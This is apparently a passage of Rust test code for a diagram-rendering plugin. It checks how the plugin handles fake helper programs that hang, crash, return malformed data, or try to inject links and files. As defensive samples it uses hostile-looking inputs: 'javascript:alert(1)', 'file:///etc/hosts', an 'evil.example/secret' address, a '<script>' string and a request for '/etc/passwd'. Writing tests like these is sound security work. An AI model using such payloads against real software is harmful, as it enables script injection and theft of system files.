                  case $sign in ZNT1) dd bs=1 count=6 >/dev/null 2>&1; if [ -e names ]; then cat names; continue; fi; while :; do sleep 0.2; done;; esac; \
                  if [ -e drawn ]; then touch again; cat second; else touch drawn; cat answer; fi; \
                  while [ ! -e next ]; do sleep 0.05; done; done";
    let names = names_bytes(&["a.svg".into(), "b.svg".into()]);
    let failed = Failure::new(Fault::Limit, 0, "").bytes();
    let bad_svg = Drawing { svg: "<svg".into(), ..good() }.bytes();
    let more = Drawing { wanted: vec![(1, "b.svg".into())], ..good() }.bytes();
    let cases = [
        ("no-names", None, None, false),
        ("bad-names", Some(&b"ZNA1\xff\xff\xff\xff"[..]), None, false),
        ("hangs", Some(&names[..]), None, true),
        ("fails", Some(&names), Some(&failed), true),
        ("bad-answer", Some(&names), Some(&b"nothing"[..].to_vec()), true),
        ("bad-svg", Some(&names), Some(&bad_svg), true),
        ("wants-more", Some(&names), Some(&more), true),
    ];
    let check = |(name, names, second, draws_again): (&str, Option<&[u8]>, Option<&Vec<u8>>, bool)| {
        let fake = Fake::new(&format!("keeps-{name}"), script);
        std::fs::copy(env!("CARGO_BIN_EXE_znotes-markdown-image"), fake.folder.join(raster::PROGRAM)).unwrap();
        let first = Drawing { wanted: vec![(1, "a.svg".into())], ..good() };
        std::fs::write(fake.folder.join("answer"), first.bytes()).unwrap();
        for (file, bytes) in [("names", names), ("second", second.map(|s| &s[..]))] {
            if let Some(bytes) = bytes {
                std::fs::write(fake.folder.join(file), bytes).unwrap();
            }
        }
        // Those that hang take all of it.
        let longest = if names.is_none() || name == "hangs" { Duration::from_secs(12) } else { PATIENT };
        let d = drawer_with(&fake.path, longest, NEVER_IDLE);
        let mut tab = Tab::new(&format!("keeps-{name}"));
        tab.write("t.json", "{}");
        tab.write("a.svg", SVG);
        // Another question stays under the picture.
        let icon = "https://a.b/own.png";
        let views = format!("theme t.json\nstyles {{\nelement Own {{\nicon {icon}\n}}\n}}");
        let drawn = tab.styled(&d, &views).unwrap_or_else(|e| panic!("{name}: {e:?}"));
        assert_eq!(drawn.size, good().size, "{name}");
        assert_eq!(drawn.warnings.iter().filter(|w| w.code == "NoIcons").count(), 1, "{name}");
        assert_eq!(drawn.lacks.needs.icons, web(&[icon]), "{name}");
        assert_eq!(fake.folder.join("again").exists(), draws_again, "{name}");
    };
    let check = &check;
    std::thread::scope(|s| cases.into_iter().for_each(|case| _ = s.spawn(move || check(case))));
}

/// A theme with more names than the list of them takes, and more icons than one picture has.
#[test]
fn themes_with_very_many_icons() {
    let d = drawer(&WITH_ICONS);
    let mut tab = Tab::new("many-icons");
    let codes = |d: &Drawing| d.warnings.iter().map(|w| w.code.to_string()).collect::<Vec<_>>();
    let of = |tag: &str, icon: &str| format!(r#"{{"tag": "{tag}", "icon": "{icon}"}}"#);
    let names: Vec<_> =
        (0..12_000).map(|i| of("Nobody", &format!("{i}.png"))).chain([of("Element", "last.png")]).collect();
    tab.write("large.json", &format!(r#"{{"elements": [{}]}}"#, names.join(",")));
    let plain = tab.styled(&d, "").unwrap();
    let drawn = tab.styled(&d, "theme large.json").unwrap();
    assert_eq!((&drawn.svg, codes(&drawn), drawn.lacks), (&plain.svg, vec!["NoIcons".to_string()], Lacks::default()));

    // Before they are there and after that.
    let theme: Vec<_> = (0..MOST_ICONS + 5).map(|i| of(&format!("T{i}"), &format!("{i}.svg"))).collect();
    tab.page("https://a.b/t.json", &format!(r#"{{"elements": [{}]}}"#, theme.join(",")));
    let model: Vec<_> = (0..MOST_ICONS + 5).map(|i| format!("s{i} = softwareSystem S{i} \"\" T{i}")).collect();
    let (model, views) = (model.join("\n"), "theme https://a.b/t.json");
    let before = tab.styled_model(&d, &model, views).unwrap();
    assert_eq!((before.lacks.needs.of_themes.len(), codes(&before)), (MOST_ICONS, vec!["NoIcons".to_string()]));
    for address in &before.lacks.needs.of_themes {
        tab.access.icons.insert(address.clone(), Page::Icon(SVG.as_bytes().into()));
    }
    let after = tab.styled_model(&d, &model, views).unwrap();
    assert_eq!((after.svg.matches("<image ").count(), codes(&after)), (MOST_ICONS, vec!["NoIcons".to_string()]));
    assert_eq!(after.lacks, Lacks::default());
}

#[test]
fn requests_with_styling() {
    let icon = Icon { width: 1, height: 2, pixels: vec![7; 8].into() };
    let link = |from, to| Link { from, path: "t".into(), to };
    let shown = |by, to| IconLink { by, name: "i".into(), to };
    let good = Styling {
        themes: vec!["{}".into()],
        named: vec![link(0, 1), link(0, 0)],
        icons: vec![icon.clone()],
        shown: vec![shown(By::Text(0), 1), shown(By::Theme(1), 0)],
    };
    let read = |styling: Styling| {
        let request = Request::Draw {
            dark: false,
            font: String::new(),
            text: "x".into(),
            files: vec![],
            links: vec![],
            bounds: Bounds::NONE,
            view: None,
            key: None,
            styling,
        };
        (Request::read(&mut &*request.bytes()), request)
    };
    let (answer, request) = read(good.clone());
    assert_eq!(answer.unwrap(), Some(request));
    let theme = Request::Icons { theme: "{}".into() };
    assert_eq!(Request::read(&mut &*theme.bytes()).unwrap(), Some(theme));
    for (about, bad) in [
        ("a theme that is not there", Styling { named: vec![link(0, 2)], ..good.clone() }),
        ("a text that is not there", Styling { named: vec![link(1, 1)], ..good.clone() }),
        ("an icon that is not there", Styling { shown: vec![shown(By::Text(0), 2)], ..good.clone() }),
        ("an icon of nobody", Styling { shown: vec![shown(By::Theme(0), 1)], ..good.clone() }),
        ("an icon of no theme", Styling { shown: vec![shown(By::Theme(2), 1)], ..good.clone() }),
        ("a large icon", Styling { icons: vec![Icon { width: ICON_SIDE + 1, ..icon.clone() }], ..good.clone() }),
        ("an empty icon", Styling { icons: vec![Icon { width: 0, ..icon }], ..good.clone() }),
        ("too many themes", Styling { themes: vec!["{}".into(); MOST_THEMES + 1], ..good.clone() }),
    ] {
        assert!(read(bad).0.is_err(), "{about}");
    }
    let names: Vec<Arc<str>> = vec!["a".into(), "".into(), "я".into()];
    assert_eq!(read_names(&mut &*names_bytes(&names)).unwrap(), names);
    assert!(read_names(&mut &*[b"ZNA1", &u32::MAX.to_le_bytes()[..]].concat()).is_err());
}

// ---- Programs that only say they are it ------------------------------------------------------------------------

/// A script in a folder of its own. It is called `<name>-program`, and writes the numbers of its processes to `pids`.
struct Fake {
    folder: PathBuf,
    path: PathBuf,
    name: String,
}

impl Fake {
    fn new(name: &str, script: &str) -> Fake {
        let folder = std::env::temp_dir().join(format!("znotes-diagram-{}-{name}", std::process::id()));
        std::fs::create_dir_all(&folder).unwrap();
        let name = format!("{name}-program");
        let path = folder.join(&name);
        let start = format!("#!/bin/sh\necho $$ >>'{0}/pids'\ncd '{0}'\n", folder.display());
        std::fs::write(&path, format!("{start}{script}\n")).unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        Fake { folder, path, name }
    }

    /// It takes the first byte of a request and answers with these bytes, then waits for more.
    fn answering(name: &str, answer: &[u8]) -> Fake {
        let fake = Fake::new(name, "head -c 1 >/dev/null; cat answer; while :; do sleep 0.2; done");
        std::fs::write(fake.folder.join("answer"), answer).unwrap();
        fake
    }

    fn started(&self) -> usize {
        std::fs::read_to_string(self.folder.join("pids")).unwrap_or_default().lines().count()
    }

    fn running(&self) -> usize {
        children(&self.name).len()
    }
}

impl Drop for Fake {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.folder);
    }
}

fn good() -> Drawing {
    let svg = r#"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 4 2"><rect width="1" onclick="x"/></svg>"#;
    Drawing {
        svg: svg.into(),
        size: (4.0, 2.0),
        backing: Backing::App,
        shown: (1, 1),
        kind: "k".into(),
        title: "<b>t</b>".into(),
        warnings: vec![Warning { code: "c".into(), text: "<i>w</i>".into() }],
        views: Views::default(),
        spots: vec![],
        wanted: vec![],
        lacks: Lacks::default(),
    }
}

/// Whatever the program says, a line is one of the text, and a link is written there.
#[test]
fn a_program_that_makes_up_links() {
    let svg = |inside: &str| {
        let start = "<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" viewBox=\"0 0 4 2\">";
        Drawing { svg: format!("{start}{inside}</svg>"), ..good() }
    };
    let link = |href: &str| format!("<a href=\"{href}\"><rect width=\"4\" height=\"2\"/></a>");
    let ask = |inside: &str, text: &str| {
        let fake = Fake::answering("links", &svg(inside).bytes());
        let (d, rx) = drawer(&fake.path);
        d.draw(1, source(text));
        rx.recv_timeout(LONG).unwrap().1.unwrap()
    };
    let text = "click a \"https://a.b/x\"\nclick b \"javascript:alert(1)\"\nclick c \"file:///etc/hosts\"";
    let area = [0.0, 0.0, 4.0, 2.0];
    let found = ask(&link("https://a.b/x"), text);
    assert_eq!(found.spots, [Spot { area, line: 0, link: Some("https://a.b/x".into()), hides: 1.0 }]);
    assert!(!found.svg.contains("a.b"), "{}", found.svg);
    for bad in
        ["https://evil.example/", "https://a.b/", "https://a.b/x?key=1", "javascript:alert(1)", "file:///etc/hosts", ""]
    {
        assert_eq!(ask(&link(bad), text).spots, [], "{bad}");
    }
    let lines = |line: &str| ask(&format!("<rect data-line=\"{line}\" width=\"4\" height=\"2\"/>"), text).spots;
    assert_eq!(lines("3"), [Spot { area, line: 3, link: None, hides: 1.0 }]);
    for bad in ["4", "0", "-1", "4294967296", "x"] {
        assert_eq!(lines(bad), [], "{bad}");
    }
    // Only so many different ones.
    let many: String = (0..100).map(|i| format!("click a \"https://a.b/{i}\"\n")).collect();
    let all: String = (0..200)
        .map(|i| {
            format!(
                "<a xlink:href=\"https://a.b/{}\"><rect x=\"{}\" width=\"0.01\" height=\"2\"/></a>",
                i % 100,
                i as f64 / 50.0
            )
        })
        .collect();
    let links: std::collections::BTreeSet<_> = ask(&all, &many).spots.into_iter().filter_map(|s| s.link).collect();
    assert_eq!(links.len(), 64);
}

/// Only an answer that is right in everything becomes a picture.
#[test]
fn wrong_answers() {
    let ask = |name: &str, answer: &[u8]| {
        let fake = Fake::answering(name, answer);
        let (d, rx) = drawer(&fake.path);
        d.draw(1, source("x"));
        let got = rx.recv_timeout(LONG).unwrap().1;
        if got == Err(Trouble::NoAnswer) {
            assert!(wait(|| fake.running() == 0), "{name}: it is stopped");
        }
        got
    };
    let drawing = good();
    let bytes = drawing.bytes();
    let got = ask("good", &bytes).unwrap();
    assert!(got.svg.contains("<rect width=\"1\">") && !got.svg.contains("onclick"), "{}", got.svg);
    // As they came: the page puts them as text.
    assert_eq!((&*got.title, &*got.warnings[0].text), ("<b>t</b>", "<i>w</i>"));
    let failure = Failure::new(Fault::Text, 7, "<script>x</script>");
    assert_eq!(ask("failure", &failure.bytes()), Err(Trouble::Failed(failure.clone())));

    let with = |at: usize, new: &[u8]| {
        let mut b = bytes.clone();
        b[at..at + new.len()].copy_from_slice(new);
        b
    };
    let huge = u32::MAX.to_le_bytes();
    let svg = bytes.len() - drawing.svg.len();
    let big = Drawing { svg: drawing.svg.replace("<rect", &(" ".repeat(LARGEST_SVG) + "<rect")), ..good() }.bytes();
    let other = |svg: &str| Drawing { svg: svg.into(), ..good() }.bytes();
    std::thread::scope(|s| {
        for (name, answer) in [
            ("a-byte-more", [&bytes[..], b"x"].concat()),
            ("two-answers", [&bytes[..], &bytes[..]].concat()),
            ("another-sign", with(0, b"X")),
            ("no-number", with(4, &f64::NAN.to_le_bytes())),
            ("no-width", with(4, &0f64.to_le_bytes())),
            ("huge-width", with(4, &1e300f64.to_le_bytes())),
            ("backing", with(20, &[3])),
            ("shown-more-than-there-are", with(21, &[2])),
            ("huge-kind", with(29, &huge)),
            ("huge-count", with(29 + 5 + 4 + 8, &huge)),
            ("huge-svg", with(svg - 4, &huge)),
            ("large-svg", big),
            ("not-utf8", with(svg + 1, &[0xff])),
            ("utf16", with(svg, b"<\0s\0v\0g\0")),
            ("no-svg", other("<html/>")),
            ("a-dtd", other("<!DOCTYPE svg><svg xmlns=\"http://www.w3.org/2000/svg\" viewBox=\"0 0 1 1\"/>")),
            ("fault", [b"ZNE4\x09", &failure.bytes()[5..]].concat()),
            ("a-byte-more-after-an-error", [&failure.bytes()[..], b"x"].concat()),
        ] {
            s.spawn(move || assert_eq!(ask(name, &answer), Err(Trouble::NoAnswer), "{name}"));
        }
    });
}

/// Pixels as they come to the plugin: the width, the height and all the bytes.
fn pixels(d: &Drawer, svg: &str) -> Result<(u32, u32, Vec<u8>), Trouble> {
    let (tx, rx) = channel();
    let part = Part { svg: svg.into(), scale: 1.0, area: [0.0, 0.0, 2.0, 1.0], background: [255; 4] };
    d.raster(Language::Mermaid, part, Box::new(move |got| _ = tx.send(got)));
    rx.recv_timeout(LONG).unwrap().map(|p| (p.raster.width, p.raster.height, p.data.to_vec()))
}

/// The program says why there are no pixels, and goes on with its work.
#[test]
fn a_drawing_without_pixels() {
    let copy = std::env::temp_dir().join(format!("znotes-pixels-{}", std::process::id()));
    std::fs::copy(&*PROGRAM, &copy).unwrap();
    let name = copy.file_name().unwrap().to_str().unwrap();
    let (d, _rx) = drawer(&copy);
    let white = (2, 1, vec![255; 8]);
    let empty = r#"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 2 1"/>"#;
    assert_eq!(pixels(&d, empty), Ok(white.clone()));
    let before = children(name);
    assert_eq!(before.len(), 1);
    let got = pixels(&d, "<svg");
    assert!(matches!(&got, Err(Trouble::Failed(f)) if f.fault == Fault::Engine && !f.message.is_empty()), "{got:?}");
    assert_eq!(pixels(&d, empty), Ok(white));
    assert_eq!(children(name), before, "it is the same process");
    std::fs::remove_file(&copy).unwrap();
}

/// Only pixels that are right in everything are taken, and only an error that is.
#[test]
fn wrong_pixels() {
    let ask = |name: &str, answer: &[u8]| {
        let fake = Fake::answering(name, answer);
        let (d, _rx) = drawer(&fake.path);
        let got = pixels(&d, "x");
        assert!(got != Err(Trouble::NoAnswer) || wait(|| fake.running() == 0), "{name}: it is stopped");
        got
    };
    let raster = |width: u32, height: u32| {
        let pixels = vec![7; width as usize * height as usize * 4];
        let raster = Raster { width, height, size: (2.0, 1.0), whole: false, wide: false, pixels };
        [&raster.header()[..], &raster.pixels].concat()
    };
    let bytes = raster(2, 1);
    assert_eq!(ask("pixels", &bytes), Ok((2, 1, vec![7; 8])));
    let failure = Failure::new(Fault::Engine, 0, "no memory");
    let failed = failure.bytes();
    assert_eq!(ask("no-pixels", &failed), Err(Trouble::Failed(failure)));
    for (name, answer) in [
        ("pixels-more", [&bytes[..], b"x"].concat()),
        ("pixels-of-another-size", raster(1, 1)),
        ("pixels-another-sign", [b"X", &bytes[1..]].concat()),
        ("pixels-a-drawing", good().bytes()),
        ("pixels-old-error", [&failed[..3], b"1", &failed[4..], &[0; 30]].concat()),
        ("pixels-fault", [&failed[..4], b"\x09", &failed[5..]].concat()),
        ("pixels-more-after-an-error", [&failed[..], b"x"].concat()),
    ] {
        assert_eq!(ask(name, &answer), Err(Trouble::NoAnswer), "{name}");
    }
}

/// The program asks for what it likes. It gets files of the folder, and no address and no question comes of that.
#[test]
fn a_program_that_asks_for_too_much() {
    let asking = |name: &str, answer: Vec<u8>| {
        // The whole request has to be read: it may be longer than a pipe holds. It is counted before the answer goes out,
        // so the count is there when the answer is.
        let script =
            "while :; do dd bs=1048576 count=1 of=/dev/null 2>/dev/null; n=$(cat n); n=$((n + 1)); echo $n >n; \
            sed \"s/NUMBER/$(printf %06d $n)/\" answer; done";
        let fake = Fake::new(name, script);
        std::fs::write(fake.folder.join("n"), "0").unwrap();
        std::fs::write(fake.folder.join("answer"), answer).unwrap();
        fake
    };
    let mut tab = Tab::new("asks");
    for i in 0..200 {
        tab.write(&format!("{i:06}"), "x");
    }
    let mut ask = |name: &str, file: u32, path: &str| {
        let fake = asking(name, Failure { file, ..Failure::new(Fault::Asked, 0, path) }.bytes());
        let d = drawer(&fake.path);
        (
            tab.draw(&d, "!include x"),
            std::fs::read_to_string(fake.folder.join("n")).unwrap().trim().parse::<u32>().unwrap(),
        )
    };
    let (got, count) = ask("many", 0, "NUMBER");
    assert_eq!((got, count), (include(Problem::TooMuch("000101".into())), 101));
    let passwd = Needs { files: ["/private/etc/passwd".into()].into(), ..Needs::default() };
    assert_eq!(ask("passwd", 0, "/etc/passwd"), (include(Problem::Needs(Box::new(passwd))), 1), "the user is asked");
    let address = "https://evil.example/secret";
    assert_eq!(ask("address", 0, address), (include(Problem::BuiltAddress(address.into())), 1));
    // The same from a program that reads Structurizr, about a line that says something else.
    let mut ask_dsl = |name: &str, file: u32, path: &str| {
        let fake = asking(name, Failure { file, top: 1, ..Failure::new(Fault::Asked, 1, path) }.bytes());
        tab.draw_model(&drawer(&fake.path), "!include 000001")
    };
    let built = Trouble::Include(Problem::BuiltAddress(address.into()));
    assert_eq!(ask_dsl("dsl-address", 0, address), placed(1, None, built.clone()));
    assert_eq!(ask_dsl("dsl-address-of-a-file", 1, address), placed(1, Some(("000001", 1)), built));
    assert_eq!(ask_dsl("dsl-again", 0, "000001"), Err(Trouble::NoAnswer));
    assert_eq!(ask_dsl("dsl-nowhere", 7, "000002"), Err(Trouble::NoAnswer));
    let mut ask = |name: &str, file: u32, path: &str| {
        let fake = asking(name, Failure { file, ..Failure::new(Fault::Asked, 0, path) }.bytes());
        (tab.draw(&drawer(&fake.path), "!include x"), 0)
    };
    assert_eq!(ask("again", 0, "000001").0, Err(Trouble::NoAnswer), "it has that already");
    assert_eq!(ask("nowhere", 7, "000001").0, Err(Trouble::NoAnswer));
}

/// 10 seconds, and not a part of the machine is taken after that. Others get their pictures meanwhile, by a second process.
#[test]
fn a_program_that_hangs() {
    let fake = Fake::new(
        "hangs",
        "if [ $(wc -l <pids) != 1 ]; then head -c 1 >/dev/null; cat answer; fi; while :; do sleep 0.2; done",
    );
    std::fs::write(fake.folder.join("answer"), good().bytes()).unwrap();
    let (d, rx) = drawer_with(&fake.path, LONGEST, NEVER_IDLE);
    let start = Instant::now();
    d.draw(1, source("1"));
    assert!(wait(|| fake.started() == 1));
    (2..=3).for_each(|i| d.draw(i, source(&i.to_string())));
    assert!(!d.forget(1), "it is being drawn");
    assert!(d.forget(3) && !d.forget(3), "it waits");
    let (job, drawn) = rx.recv_timeout(LONG).unwrap();
    assert!(job == 2 && drawn.is_ok() && start.elapsed() < Duration::from_secs(5), "{job} {:?}", start.elapsed());
    assert_eq!(rx.recv_timeout(LONG).unwrap(), (1, Err(Trouble::TooLong)));
    assert!((10..13).contains(&start.elapsed().as_secs()));
    assert_eq!(fake.started(), 2);
    assert!(wait(|| fake.running() == 1));
    drop(d);
    assert!(wait(|| fake.running() == 0), "the plugin is turned off");
}

#[test]
fn a_program_that_ends() {
    // It ends with every second request, before the answer: nobody notices.
    let fake = Fake::new("ends", "head -c 1 >/dev/null; cat answer; exit 0");
    std::fs::write(fake.folder.join("answer"), good().bytes()).unwrap();
    let (d, rx) = drawer(&fake.path);
    for i in 1..=3 {
        d.draw(i, source("x"));
        let drawn = rx.recv_timeout(LONG).unwrap().1;
        assert!(drawn.is_ok() || drawn == Err(Trouble::NoAnswer), "{drawn:?}");
        std::thread::sleep(Duration::from_millis(100));
    }
    // One that never answers is not asked again about the same text.
    let fake = Fake::new("never", "exit 1");
    let (d, rx) = drawer(&fake.path);
    d.draw(1, source("x"));
    assert_eq!(rx.recv_timeout(LONG).unwrap(), (1, Err(Trouble::NoAnswer)));
    assert_eq!(fake.started(), 1);
    let (d, rx) = drawer(Path::new("/no/such/program"));
    d.draw(1, source("x"));
    assert!(
        matches!(rx.recv_timeout(LONG).unwrap().1, Err(Trouble::NoProcess(why)) if why.contains("/no/such/program"))
    );
}

/// JavaScriptCore of macOS crashes once in a long while, whatever the text is: https://bugs.webkit.org/show_bug.cgi?id=311776
#[test]
fn a_program_that_crashes() {
    let crash = "head -c 1 >/dev/null; kill -TRAP $$";
    let fake = Fake::new("crashes-once", &format!("if [ $(wc -l <pids) = 1 ]; then {crash}; fi; cat answer; cat"));
    std::fs::write(fake.folder.join("answer"), good().bytes()).unwrap();
    let (d, rx) = drawer(&fake.path);
    d.draw(1, source("x"));
    let (job, drawn) = rx.recv_timeout(LONG).unwrap();
    assert!(job == 1 && drawn.is_ok(), "{drawn:?}");
    assert_eq!(fake.started(), 2);
    // The text may be the reason after all.
    let fake = Fake::new("crashes-always", crash);
    let (d, rx) = drawer(&fake.path);
    d.draw(1, source("x"));
    assert_eq!(rx.recv_timeout(LONG).unwrap(), (1, Err(Trouble::NoAnswer)));
    assert_eq!(fake.started(), 2);
}

/// The real program ends without work, and is started again.
#[test]
fn an_idle_program_ends() {
    let copy = std::env::temp_dir().join(format!("znotes-idle-{}", std::process::id()));
    std::fs::copy(&*PROGRAM, &copy).unwrap();
    let name = copy.file_name().unwrap().to_str().unwrap();
    // The processes are counted before the time without work begins: after it, on a slow machine, there may be none.
    let (tx, rx) = channel();
    let (tx, running) = (Mutex::new(tx), name.to_string());
    let done = Arc::new(move |_, drawn: Result<Drawing, Trouble>| {
        tx.lock().unwrap().send((drawn.is_ok(), children(&running).len())).is_ok()
    });
    let d = Drawer::with(copy.clone(), done, PATIENT, Duration::from_millis(500), || false);
    assert_eq!(children(name).len(), 0, "nothing runs before it is needed");
    for i in 1..=2 {
        d.draw(i, source("graph TD; A-->B"));
        assert_eq!(rx.recv_timeout(LONG).unwrap(), (true, 1));
        assert!(wait(|| children(name).is_empty()));
    }
    std::fs::remove_file(&copy).unwrap();
}

/// An endless drawing cannot be asked for, but one that takes all the memory or time ends too.
#[test]
fn the_program_does_not_outlive_its_reader() {
    let mut raw = Raw::new(Language::Mermaid);
    raw.draw("graph TD; A-->B").unwrap();
    drop(raw.0.stdin.take());
    assert!(wait(|| raw.0.ended().is_some_and(|s| s.success())));
    let mut raw = Raw::new(Language::PlantUml);
    raw.0.stdin.as_mut().unwrap().write_all(b"ZND6\0\0\0\xff\xff\xff\xff").unwrap();
    assert!(wait(|| raw.0.ended().is_some_and(|s| s.code() == Some(1))));
}
